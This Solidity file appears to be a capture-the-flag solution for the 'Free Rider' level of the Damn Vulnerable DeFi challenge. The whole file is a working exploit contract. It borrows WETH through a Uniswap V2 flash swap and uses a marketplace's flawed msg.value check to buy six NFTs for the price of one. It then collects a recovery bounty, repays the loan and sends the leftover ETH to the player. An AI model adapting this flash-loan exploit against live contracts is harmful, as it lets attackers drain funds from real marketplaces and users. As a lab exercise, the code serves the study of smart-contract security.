// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {IUniswapV2Pair} from "@uniswap/v2-core/contracts/interfaces/IUniswapV2Pair.sol";
import {IERC721Receiver} from "@openzeppelin/contracts/token/ERC721/IERC721Receiver.sol";
import {WETH} from "solmate/tokens/WETH.sol";
import {FreeRiderNFTMarketplace} from "../../src/free-rider/FreeRiderNFTMarketplace.sol";
import {FreeRiderRecoveryManager} from "../../src/free-rider/FreeRiderRecoveryManager.sol";
import {DamnValuableNFT} from "../../src/DamnValuableNFT.sol";

contract FreeRiderAttacker is IERC721Receiver {
    WETH weth;
    IUniswapV2Pair uniswapPair;
    FreeRiderNFTMarketplace marketplace;
    FreeRiderRecoveryManager recoveryManager;
    DamnValuableNFT nft;
    address player;

    uint256 constant NFT_PRICE = 15 ether;

    constructor(
        WETH _weth,
        IUniswapV2Pair _uniswapPair,
        FreeRiderNFTMarketplace _marketplace,
        FreeRiderRecoveryManager _recoveryManager,
        DamnValuableNFT _nft,
        address _player
    ) {
        weth = _weth;
        uniswapPair = _uniswapPair;
        marketplace = _marketplace;
        recoveryManager = _recoveryManager;
        nft = _nft;
        player = _player;
    }

    function startAttack() external {
        uniswapPair.swap(NFT_PRICE, 0, address(this), hex"01");
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external {
        require(msg.sender == address(uniswapPair), "not pair");
        weth.withdraw(NFT_PRICE);
        uint256[] memory tokenIds = new uint256[](6);
        for (uint256 i = 0; i < 6; i++) {
            tokenIds[i] = i;
        }
        marketplace.buyMany{value: NFT_PRICE}(tokenIds);
        for (uint256 i = 0; i < 6; i++) {
            nft.safeTransferFrom(address(this), address(recoveryManager), i, abi.encode(player));
        }
        uint256 fee = (NFT_PRICE * 3) / 997 + 1;
        weth.deposit{value: NFT_PRICE + fee}();
        weth.transfer(address(uniswapPair), NFT_PRICE + fee);
        payable(player).transfer(address(this).balance);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return IERC721Receiver.onERC721Received.selector;
    }

    receive() external payable {}
}
